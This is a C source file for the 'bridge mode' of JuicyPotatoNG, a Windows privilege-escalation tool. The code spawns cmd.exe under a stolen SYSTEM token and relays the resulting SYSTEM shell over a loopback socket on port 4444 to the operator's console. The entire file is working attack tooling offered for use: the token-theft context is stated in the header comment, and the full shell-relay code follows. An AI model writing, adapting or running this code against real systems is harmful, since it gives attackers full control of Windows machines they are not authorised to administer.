/*
 * Bridge mode for JuicyPotatoNG.
 *
 *   console <-> listener socket <-> bridge child <-> pipes <-> program
 *
 * Parent (-i / -w):  BridgeStartListener() binds 127.0.0.1:<port> and arms the
 *                    relay thread. The caller then launches
 *                        "<self>" --bridge <port> "<program>" "<args>"
 *                    with the stolen SYSTEM token.
 *
 * Child (--bridge):  BridgeRunClient() connects back to the listener, spawns
 *                    <program> with pipe-backed std handles and relays bytes
 *                    between the socket and the pipes until either side closes.
 *
 * Loopback only. Ported from decoder-it/TokenStealer's local bridge.
 */

#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <conio.h>
#include <stdio.h>
#include <stdlib.h>
#include <strsafe.h>

#include "Bridge.h"

#pragma comment(lib, "ws2_32.lib")

BOOL    g_BridgeMode = FALSE;
BOOL    g_UseBridge = FALSE;
int     g_BridgePort = 4444;
wchar_t g_BridgeProgram[1024] = L"cmd.exe";
wchar_t g_BridgeArgs[2048] = L"";

static SOCKET g_ListenSocket = INVALID_SOCKET;
static HANDLE g_ListenerThread = NULL;

typedef struct _RelayCtx { HANDLE pipe; SOCKET sock; } RelayCtx;

/* ------------------------------------------------------------------------- */
/* Child side                                                                */
/* ------------------------------------------------------------------------- */

static DWORD WINAPI SockToPipe(LPVOID p)
{
	RelayCtx* c = (RelayCtx*)p;
	char buf[4096];
	int n;
	DWORD written;

	for (;;)
	{
		n = recv(c->sock, buf, (int)sizeof(buf), 0);
		if (n <= 0)
			break;
		if (!WriteFile(c->pipe, buf, (DWORD)n, &written, NULL))
			break;
	}
	return 0;
}

static DWORD WINAPI PipeToSock(LPVOID p)
{
	RelayCtx* c = (RelayCtx*)p;
	char buf[4096];
	DWORD n;

	for (;;)
	{
		if (!ReadFile(c->pipe, buf, (DWORD)sizeof(buf), &n, NULL) || n == 0)
			break;
		if (send(c->sock, buf, (int)n, 0) == SOCKET_ERROR)
			break;
	}
	return 0;
}

void BridgeRunClient(void)
{
	WSADATA wsa;
	SOCKET s;
	struct sockaddr_in addr;
	SECURITY_ATTRIBUTES sa;
	STARTUPINFOW si;
	PROCESS_INFORMATION pi;
	HANDLE inR = NULL, inW = NULL, outR = NULL, outW = NULL;
	HANDLE th[2];
	RelayCtx toChild, fromChild;
	BOOL ok;
	wchar_t cmdLine[4096];
	const wchar_t* prog = (g_BridgeProgram[0] != L'\0') ? g_BridgeProgram : L"cmd.exe";

	/* lpCommandLine must contain the program name as argv[0]; quote it so paths
	   with spaces survive, then append any operator-supplied arguments. */
	if (g_BridgeArgs[0] != L'\0')
		StringCchPrintfW(cmdLine, 4096, L"\"%ls\" %ls", prog, g_BridgeArgs);
	else
		StringCchPrintfW(cmdLine, 4096, L"\"%ls\"", prog);

	if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
		return;

	s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
	if (s == INVALID_SOCKET)
	{
		WSACleanup();
		return;
	}

	ZeroMemory(&addr, sizeof(addr));
	addr.sin_family = AF_INET;
	addr.sin_port = htons((u_short)g_BridgePort);
	if (inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr) != 1)
	{
		closesocket(s);
		WSACleanup();
		return;
	}
	if (connect(s, (struct sockaddr*)&addr, (int)sizeof(addr)) == SOCKET_ERROR)
	{
		closesocket(s);
		WSACleanup();
		return;
	}

	sa.nLength = sizeof(sa);
	sa.lpSecurityDescriptor = NULL;
	sa.bInheritHandle = TRUE;

	if (!CreatePipe(&inR, &inW, &sa, 0))
	{
		closesocket(s);
		WSACleanup();
		return;
	}
	SetHandleInformation(inW, HANDLE_FLAG_INHERIT, 0);

	if (!CreatePipe(&outR, &outW, &sa, 0))
	{
		CloseHandle(inR);
		CloseHandle(inW);
		closesocket(s);
		WSACleanup();
		return;
	}
	SetHandleInformation(outR, HANDLE_FLAG_INHERIT, 0);

	ZeroMemory(&si, sizeof(si));
	si.cb = sizeof(si);
	si.dwFlags = STARTF_USESTDHANDLES;
	si.hStdInput = inR;
	si.hStdOutput = outW;
	si.hStdError = outW;

	ok = CreateProcessW(
		prog,
		cmdLine,
		NULL, NULL, TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

	CloseHandle(inR);
	CloseHandle(outW);

	if (!ok)
	{
		char msg[160];
		int len = sprintf_s(msg, sizeof(msg),
			"[-] bridge: CreateProcessW(%ls) failed (%lu)\r\n", prog, GetLastError());
		if (len > 0)
			send(s, msg, len, 0);
		CloseHandle(inW);
		CloseHandle(outR);
		closesocket(s);
		WSACleanup();
		return;
	}
	CloseHandle(pi.hThread);

	toChild.pipe = inW;
	toChild.sock = s;
	fromChild.pipe = outR;
	fromChild.sock = s;

	th[0] = CreateThread(NULL, 0, SockToPipe, &toChild, 0, NULL);
	th[1] = CreateThread(NULL, 0, PipeToSock, &fromChild, 0, NULL);

	if (th[0] == NULL || th[1] == NULL)
	{
		shutdown(s, SD_BOTH);
		TerminateProcess(pi.hProcess, 0);
		if (th[0]) { WaitForSingleObject(th[0], 1000); CloseHandle(th[0]); }
		if (th[1]) { WaitForSingleObject(th[1], 1000); CloseHandle(th[1]); }
		CloseHandle(inW);
		CloseHandle(outR);
		CloseHandle(pi.hProcess);
		closesocket(s);
		WSACleanup();
		return;
	}

	WaitForMultipleObjects(2, th, FALSE, INFINITE);

	shutdown(s, SD_BOTH);
	TerminateProcess(pi.hProcess, 0);
	WaitForSingleObject(th[0], 1000);
	WaitForSingleObject(th[1], 1000);

	CloseHandle(th[0]);
	CloseHandle(th[1]);
	CloseHandle(inW);
	CloseHandle(outR);
	CloseHandle(pi.hProcess);
	closesocket(s);
	WSACleanup();
}

/* ------------------------------------------------------------------------- */
/* Parent side                                                               */
/* ------------------------------------------------------------------------- */

static void ConsoleRelay(SOCKET cs)
{
	for (;;)
	{
		while (_kbhit())
		{
			int ch = _getch();
			if (ch == 0 || ch == 224) { _getch(); continue; }
			if (ch == 13)
			{
				char crlf[2];
				crlf[0] = '\r';
				crlf[1] = '\n';
				send(cs, crlf, 2, 0);
				putchar('\n');
			}
			else if (ch == 8)
			{
				char b = 8;
				send(cs, &b, 1, 0);
				printf("\b \b");
			}
			else
			{
				char b = (char)ch;
				send(cs, &b, 1, 0);
				putchar(ch);
			}
			fflush(stdout);
		}

		{
			fd_set rr;
			struct timeval t2;
			int ready;
			FD_ZERO(&rr);
			FD_SET(cs, &rr);
			t2.tv_sec = 0;
			t2.tv_usec = 50000;
			ready = select(0, &rr, NULL, NULL, &t2);
			if (ready > 0)
			{
				char buf[4096];
				int n = recv(cs, buf, (int)sizeof(buf), 0);
				if (n <= 0)
					break;
				fwrite(buf, 1, (size_t)n, stdout);
				fflush(stdout);
			}
		}
	}
}

static DWORD WINAPI ListenerThreadProc(LPVOID param)
{
	SOCKET ls = (SOCKET)(ULONG_PTR)param;
	SOCKET cs;
	fd_set rf;
	struct timeval tv;
	int r;

	FD_ZERO(&rf);
	FD_SET(ls, &rf);
	tv.tv_sec = 30;
	tv.tv_usec = 0;
	r = select(0, &rf, NULL, NULL, &tv);
	if (r <= 0)
	{
		printf("[-] No bridge connection (timeout).\n");
		fflush(stdout);
		return 1;
	}

	cs = accept(ls, NULL, NULL);
	if (cs == INVALID_SOCKET)
	{
		printf("[-] accept() failed (%d).\n", WSAGetLastError());
		fflush(stdout);
		return 1;
	}

	printf("[+] SYSTEM shell connected. Type commands here; type 'exit' to end.\n");
	fflush(stdout);

	ConsoleRelay(cs);

	printf("\n[*] Bridge closed.\n");
	fflush(stdout);
	closesocket(cs);
	return 0;
}

BOOL BridgeStartListener(int port)
{
	WSADATA wsa;
	SOCKET ls;
	struct sockaddr_in addr;
	DWORD tid;
	BOOL on = TRUE;

	if (g_ListenerThread != NULL)
		return TRUE;

	if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0)
	{
		printf("[-] WSAStartup failed (%d).\n", WSAGetLastError());
		return FALSE;
	}

	ls = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
	if (ls == INVALID_SOCKET)
	{
		printf("[-] socket() failed (%d).\n", WSAGetLastError());
		WSACleanup();
		return FALSE;
	}

	setsockopt(ls, SOL_SOCKET, SO_REUSEADDR, (const char*)&on, sizeof(on));

	ZeroMemory(&addr, sizeof(addr));
	addr.sin_family = AF_INET;
	addr.sin_port = htons((u_short)port);
	if (inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr) != 1)
	{
		printf("[-] inet_pton failed.\n");
		closesocket(ls);
		WSACleanup();
		return FALSE;
	}

	if (bind(ls, (struct sockaddr*)&addr, (int)sizeof(addr)) == SOCKET_ERROR)
	{
		printf("[-] bind() on 127.0.0.1:%d failed (%d). Port in use?\n", port, WSAGetLastError());
		closesocket(ls);
		WSACleanup();
		return FALSE;
	}
	if (listen(ls, 1) == SOCKET_ERROR)
	{
		printf("[-] listen() failed (%d).\n", WSAGetLastError());
		closesocket(ls);
		WSACleanup();
		return FALSE;
	}

	g_ListenSocket = ls;
	g_ListenerThread = CreateThread(NULL, 0, ListenerThreadProc, (LPVOID)(ULONG_PTR)ls, 0, &tid);
	if (g_ListenerThread == NULL)
	{
		printf("[-] CreateThread failed (%lu).\n", GetLastError());
		closesocket(ls);
		g_ListenSocket = INVALID_SOCKET;
		WSACleanup();
		return FALSE;
	}

	return TRUE;
}

void BridgeWaitForShell(void)
{
	if (g_ListenerThread == NULL)
		return;

	WaitForSingleObject(g_ListenerThread, INFINITE);
	CloseHandle(g_ListenerThread);
	g_ListenerThread = NULL;

	if (g_ListenSocket != INVALID_SOCKET)
	{
		closesocket(g_ListenSocket);
		g_ListenSocket = INVALID_SOCKET;
	}
	WSACleanup();
}

void BridgeStopListener(void)
{
	if (g_ListenSocket != INVALID_SOCKET)
	{
		closesocket(g_ListenSocket);
		g_ListenSocket = INVALID_SOCKET;
	}
	if (g_ListenerThread != NULL)
	{
		WaitForSingleObject(g_ListenerThread, 3000);
		CloseHandle(g_ListenerThread);
		g_ListenerThread = NULL;
	}
	WSACleanup();
}
